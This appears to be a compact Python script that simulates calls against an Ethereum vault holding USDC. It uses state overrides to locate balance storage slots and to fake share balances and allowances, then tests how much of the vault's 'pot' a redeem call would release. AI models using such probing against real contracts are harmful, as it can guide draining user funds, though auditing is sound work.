exec(open('nest.py').read().split("a=A['6330a14f']")[0])
US='0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48';ER=int('52c63247e1f47db19d5ce0460030c497f067ca4cebf71ba98eeadabe20bace00',16);OUT={}
for w,v,sh in(('7488b23f','0xe154b281bd9ef3bd94df2364799d0b22b1d4ebd0','0x7488b23f4c26b44eef2e0766896be47443e86d79'),):
    x=mc([(v,cd('authority()')),(v,cd('share()')),(v,cd('asset()'))]);au=ad(x[0]);CC=lambda s:keccak(text='canCall(address,address,bytes4)')[:4]+encode(['address','address','bytes4'],[X,v,bytes.fromhex(s)])
    pot=int(call(US,cd('balanceOf(address)',sh))[0],16);op=call(au,CC('77a84317'))[0];sup=int(call(sh,cd('totalSupply()'))[0],16);print('==',w,v,'auth',au,'share ok',ad(x[1])==sh,'asset',ad(x[2]),'open',int(op,16) if op else op,'pot',pot/1e6,'supply',sup/1e6)
    sl=None
    for base in list(range(0,12))+[ER]:
        k='0x'+keccak(encode(['address','uint256'],[X,base])).hex();r,_=call(sh,cd('balanceOf(address)',X),{sh:{'stateDiff':{k:'0x'+f'{10**9:064x}'}}})
        if r and int(r,16)==10**9: sl=base;break
    for q in(1,int(pot*.9),int(pot*.97),int(pot*1.2)+1,10**8):
        bl='0x'+keccak(encode(['address','uint256'],[X,sl])).hex()
        for ab in(sl+1,):
            al='0x'+keccak(encode(['address','bytes32'],[v,keccak(encode(['address','uint256'],[X,ab]))])).hex()
            r,e=call(v,bytes.fromhex('77a84317')+encode(['uint256','address','address'],[q,X,X]),{sh:{'stateDiff':{bl:'0x'+f'{q:064x}',al:'0x'+f'{q:064x}'}}});print('  redeem',q/1e6,r and [int(r[2+64*i:66+64*i],16)/1e6 for i in range(2)],str(e)[:140] if e else '');OUT[w+str(q)]=(r,bl,al)
